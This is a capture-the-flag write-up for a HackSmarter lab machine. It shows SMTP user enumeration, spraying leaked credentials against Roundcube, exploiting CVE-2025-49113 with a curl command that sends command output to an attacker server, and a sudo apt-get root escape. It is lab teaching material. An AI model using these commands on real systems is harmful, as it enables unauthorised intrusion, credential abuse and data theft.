---
title: "HackSmarter: Aftermath"
categories: ctf
tags: [linux, web, roundcube, smtp, cve-2025-49113, gtfobins, sudo]
ctf:
  platform: HackSmarter
  machine: Aftermath
  os: Linux
  foothold: Roundcube RCE (CVE-2025-49113) after credential spraying
  privesc: sudo apt-get GTFOBins
summary: >-
  A leaked list of names and passwords from DeHashed is validated against the target by enumerating SMTP users with smtp-user-enum and then spraying Roundcube webmail, giving valid credentials for maria. The exposed Roundcube version is vulnerable to CVE-2025-49113, an authenticated PHP object deserialization bug that yields remote code execution. From the www-data shell, sudo rights on apt-get provide a trivial root escalation via GTFOBins.
---


* TOC
{:toc}

## Scenario

You have been assigned a penetration test against a Linux server in the client's network. The objective is to gain root access, with three flags planted on the system to demonstrate impact.

For initial access, another team member pulled a list of names and passwords from DeHashed but is unsure whether any of them are valid.

## Information gathering

A full TCP scan with service detection shows SSH, SMTP and HTTP open.

```
nmap -sC -sV $target -oA nmap/aftermath -vv -p-
```

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
25/tcp open  smtp    syn-ack ttl 62 Postfix smtpd
80/tcp open  http    syn-ack ttl 62 Apache httpd 2.4.52 ((Ubuntu))
|_http-title: Home
Service Info: Host: kali; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Port 25 (SMTP) being exposed is useful given the supplied list of names, since we can validate which of them are real accounts.

## Website enumeration

Directory brute-forcing the web root uncovers a Roundcube webmail instance.

```
dirsearch -u http://aftermath.hsm/
```

```
[10:19:15] 200 -    1KB - /index.html
[10:19:25] 400 -   301B - /Office/graph.php#xxe
[10:19:34] 200 -    5KB - /roundcube/index.php
```

Roundcube is a PHP webmail client. A few useful fingerprints: the HTML source often leaks `rcversion` (via `rcmail.env.rcversion`), the default install path is `/var/www/html/roundcube`, and the main config lives at `config/config.inc.php`. Access requires valid mail credentials, which lines up with the SMTP service and the supplied name list.

## Initial access as maria

Rather than brute-forcing every name and password combination, we first filter the list down to valid accounts using smtp-user-enum against port 25.

```
smtp-user-enum -M VRFY -U names.txt -t aftermath.hsm
```

```
######## Scan started at Sat Sep 12 16:21:16 2026 #########
aftermath.hsm: maria exists
aftermath.hsm: kali exists
######## Scan completed at Sat Sep 12 16:21:26 2026 #########
2 results.
```

That leaves two valid users to spray against Roundcube. Instead of writing a sprayer from scratch, we use a rate-limiting-aware script, [cubeSpraying](https://github.com/robotshell/cubeSpraying).

```
uv run --with requests cubeSpraying.py \
  --url http://10.1.73.59/roundcube/ --usernames maria --passwords ../passwords.txt
```

```
*************************************************
[SUCCESS] Valid credentials found: maria:REDACTED
*************************************************
```

Logging in as maria, the initial access flag sits in the only email in her inbox.

![Roundcube inbox with the initial access flag](/assets/img/hacksmarter-aftermath/01.png)

With a session established, the next step is to fingerprint the exact Roundcube version, which turns out to be out of date.

![Roundcube version string](/assets/img/hacksmarter-aftermath/02.png)

Searching for CVEs against that version turns up CVE-2025-49113, a critical (CVSS 9.9) authenticated remote code execution bug. Roundcube Webmail before 1.5.10 and 1.6.x before 1.6.11 fail to validate the `_from` parameter in `program/actions/settings/upload.php`, leading to PHP object deserialization. An authenticated user can inject a serialized PHP object that the server deserializes and executes. We are authenticated as maria, so this is directly exploitable with a [public PoC](https://github.com/hakaioffsec/CVE-2025-49113-exploit).

We stand up a web server to receive the output of the commands we run.

```
sudo python -m http.server 80
```

We run `id` and exfiltrate the result by curling it back to our server, base64-encoding the output so it survives URL parsing.

```
php CVE-2025-49113.php http://10.1.33.82/roundcube/ maria 'REDACTED' 'curl http://10.200.89.30/$(id|base64 -w0)'
```

![Command execution through the Roundcube deserialization exploit](/assets/img/hacksmarter-aftermath/03.png)

Using `-w0` keeps the base64 on a single line so it stays alphanumeric for a clean URL. With code execution as www-data, the user flag is at `/usr/user.txt`.

```
find -type f -name 'user.txt' 2>/dev/null
cat /usr/user.txt
```

![Shell as www-data and the user flag](/assets/img/hacksmarter-aftermath/04.png)

## Shell as root

Enumerating as www-data, we find that the account can run `/usr/bin/apt-get` as root via sudo, a well-known privilege escalation vector.

```
sudo -l
```

![sudo -l showing apt-get runnable as root](/assets/img/hacksmarter-aftermath/05.png)

GTFOBins documents an [apt-get sudo escape](https://gtfobins.org/gtfobins/apt-get/#sudo). It abuses the `-o` flag to set an `APT::Update::Pre-Invoke` hook that runs `/bin/sh` as root before the update begins, spawning a root shell.

```
sudo /usr/bin/apt-get update -o APT::Update::Pre-Invoke::=/bin/sh
```

This returns a root shell, and the final flag is at `/root/root.txt`.

![Root shell and the final flag](/assets/img/hacksmarter-aftermath/06.png)

## References

- [NVD: CVE-2025-49113](https://nvd.nist.gov/vuln/detail/CVE-2025-49113)
- [hakaioffsec/CVE-2025-49113-exploit](https://github.com/hakaioffsec/CVE-2025-49113-exploit)
- [apt-get | GTFOBins](https://gtfobins.org/gtfobins/apt-get/#sudo)
- [robotshell/cubeSpraying](https://github.com/robotshell/cubeSpraying)
